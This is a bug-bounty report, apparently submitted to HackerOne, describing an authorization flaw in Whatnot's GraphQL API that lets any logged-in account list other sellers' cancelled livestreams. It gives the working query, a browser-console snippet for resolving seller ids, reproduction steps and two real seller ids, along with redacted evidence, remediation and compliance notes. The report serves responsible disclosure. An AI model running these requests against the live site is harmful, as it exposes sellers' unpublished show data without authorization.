# IDOR: Any authenticated user can list another seller's cancelled livestreams

**Program:** Whatnot (HackerOne, public)  
**Asset:** `https://www.whatnot.com` — GraphQL `POST /services/graphql/`  
**Researcher:** `gt57` (owned account, H1 alias)  
**Severity:** Medium (4.3) as recorded by HackerOne — `CVSS:3.0/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N`  
**Status:** **Submitted — HackerOne #4284895** (New/Open, Medium 4.3, private) on 2026-12-09. Trial report (Signal not yet calculated).

---

## Summary

The seller-hub GraphQL field `livestreamsByUserId` accepts an arbitrary `userId` and returns that seller's livestreams for any requested status. For the non-public `CANCELLED` status, the resolver does not verify that the authenticated viewer is the seller. Any authenticated Whatnot account can therefore enumerate another seller's **cancelled livestreams** — including their UUIDs, titles, scheduled start times, thumbnails, and descriptions (when set).

The cancelled shows are not listed on the seller's public profile (`/user/<seller>/shows` shows only upcoming shows), and their `/live/<uuid>` pages are not available without authentication. The query turns "you must know the random UUID" into "list every cancelled show for any seller".

The same resolver correctly enforces ownership for other private data: `getAccountStandingOverview(userId: <seller>)` returns `Viewer unauthorized`, and `getSellerCommission(sellerId: <seller>)` returns `null`. `livestreamsByUserId` is the outlier.

---

## Affected operation

```
query SellerHubGetMyLivestreams(
  $statuses: [LiveStreamStatus!],
  $userId: ID,
  $first: Int,
  $after: String
) {
  livestreamsByUserId(
    statuses: $statuses,
    userId: $userId,
    first: $first,
    after: $after,
    sortKey: START_TIME
  ) {
    edges {
      node {
        id
        title
        description
        status
        startTime
        thumbnail { id url }
        primaryShowFormatTag { id name }
      }
    }
    pageInfo { hasNextPage endCursor }
  }
}
```

Endpoint used by the web app:

```
POST https://www.whatnot.com/services/graphql/?operationName=SellerHubGetMyLivestreams&ssr=0
content-type: application/json
authorization: Cookie
X-HackerOne-Research: gt57

{"operationName":"SellerHubGetMyLivestreams","query":"<above>","variables":{"statuses":["CANCELLED"],"userId":"<victim seller numeric id>","first":5,"after":null}}
```

`authorization: Cookie` is the app's own cookie-auth sentinel: the web client uses it for `/services/api/v2/refresh`, and the GraphQL gateway accepts it to authenticate the HttpOnly session cookies. A tester can alternatively intercept the app's own `SellerHubGetMyLivestreams` request and change `userId`/`statuses` while keeping the app's bearer token.

The seller's numeric `userId` is public: `getUser(username: "<seller>")` returns a global id (`PublicUserNode:<numeric>`), and the numeric part is accepted directly.

---

## Steps to reproduce

1. Log in to `https://www.whatnot.com` with any owned account (a normal buyer account is enough).
2. In the browser DevTools console on `www.whatnot.com`, resolve a public seller to its numeric id:
   ```js
   const r = await fetch('/services/graphql/?operationName=GetUser&ssr=0', {
     method: 'POST', credentials: 'include',
     headers: {'content-type':'application/json','authorization':'Cookie','x-whatnot-app':'whatnot-web','X-HackerOne-Research':'gt57'},
     body: JSON.stringify({
       operationName: 'GetUser',
       query: 'query GetUser($u:String){ getUser(username:$u, excludeBanned:false){ id username } }',
       variables: {u: '<seller username>'}
     })
   });
   const id = (await r.json()).data.getUser.id; // base64 of PublicUserNode:<numeric>
   const numeric = atob(id).split(':')[1];
   ```
3. Query the seller's cancelled shows with the operation above and:
   ```json
   {"statuses":["CANCELLED"],"userId":"<numeric>","first":5,"after":null}
   ```
4. The response contains `CANCELLED` show nodes belonging to that seller, with UUID, title, start time, thumbnail, and description.
5. Open `https://www.whatnot.com/user/<seller>/shows` — the cancelled show is **not** listed (only "Upcoming Shows").
6. Open the returned `/live/<uuid>` URL in a logged-out context — the page is not available without authentication.

**Control:** the same query with your own numeric id returns `{"edges":[]}` (you have no shows), and the same query without the `authorization` header returns `{"livestreamsByUserId":null}`.

---

## Evidence (redacted)

Request (values redacted):

```json
{
  "operationName": "SellerHubGetMyLivestreams",
  "variables": {"statuses":["CANCELLED"],"userId":"<victim numeric id>","first":5,"after":null}
}
```

Response shape:

```json
{
  "data": {
    "livestreamsByUserId": {
      "edges": [
        {
          "node": {
            "id": "<cancelled show uuid>",
            "title": "<redacted>",
            "description": "",
            "status": "CANCELLED",
            "startTime": <timestamp>,
            "thumbnail": {"id": "<image id>", "url": "<signed image url>"},
            "primaryShowFormatTag": {"id": "<tag id>", "name": "primary_show_format_breakers"}
          }
        }
      ],
      "pageInfo": {"hasNextPage": false, "endCursor": null}
    }
  }
}
```

Reproduced against two independent public sellers; both returned multiple `CANCELLED` nodes that are absent from their public `/shows` pages. One seller's numeric id was `14649598` and another's `184629` (public ids from `getUser`; show titles/UUIDs are redacted here).

Controls verified in the same session:

| Query | Result |
|---|---|
| `livestreamsByUserId(userId: <own id>, statuses:["CANCELLED"])` | `edges: []` |
| `livestreamsByUserId(userId: <victim id>, statuses:["CANCELLED"])` **without** `authorization` | `null` |
| `getAccountStandingOverview(userId: <victim id>)` | `null` + `Viewer unauthorized` |
| `getSellerCommission(sellerId: <victim id>)` | `null` |
| `livestreamsByUserId(userId: <victim id>, statuses:["CREATED"])` | public upcoming shows (also listed on `/shows`) |

The `CREATED` status is intentionally public (upcoming shows are shown on the profile); the issue is specifically the non-public `CANCELLED` state.

---

## Impact

An authenticated attacker can enumerate, for any seller:

- the UUIDs of cancelled livestreams,
- their titles and descriptions (when set),
- scheduled start times and thumbnails.

Cancelled shows are not listed on the public profile and their `/live/<uuid>` pages are not available without authentication; the query expands access from "know the random UUID" to "list every cancelled show for any seller". This can reveal unreleased show plans, event schedules, or business information a seller chose not to publish.

No PII, payment data, or private messages were accessed; no state-changing request was made. The impact is confidentiality-only and low.

---

## Remediation

In the `livestreamsByUserId` resolver:

- When `statuses` contains a non-public state (at least `CANCELLED`; consider `STOPPED`), require the authenticated viewer to be the seller (`userId` absent or equal to the viewer's id). Ignore a supplied `userId` and resolve against the session user for seller-hub queries.
- Expose only public statuses (`PLAYING`, `CREATED`, `ENDED`) to other viewers, and authorize per-status rather than only at the field level.
- Prefer splitting the seller-hub "my livestreams" query from the public seller-profile shows query, so the seller-hub field cannot be called with another seller's id at all.
- Add a regression test: authenticated user A calls `livestreamsByUserId(userId: B, statuses: ["CANCELLED"])` and must receive an authorization error or an empty result.

---

## Compliance notes

- Tested only with an owned Whatnot account; no other user's PII, payment data, or private messages were accessed.
- Only the minimum non-PII metadata needed to demonstrate the issue was read; seller names, show titles, UUIDs, and timestamps are redacted in this report and were not exported or retained.
- All requests were to in-scope `www.whatnot.com`; `X-HackerOne-Research: gt57` was sent on unauthenticated probes.
- No automated scanning, no bulk ID sweeps, no state-changing requests.
- **Submitted to HackerOne as report #4284895** on 2026-12-09 (New/Open, Medium 4.3). Attachments: `findings/whatnot/evidence/01-live-response.png`, `findings/whatnot/evidence/02-public-profile.png`.
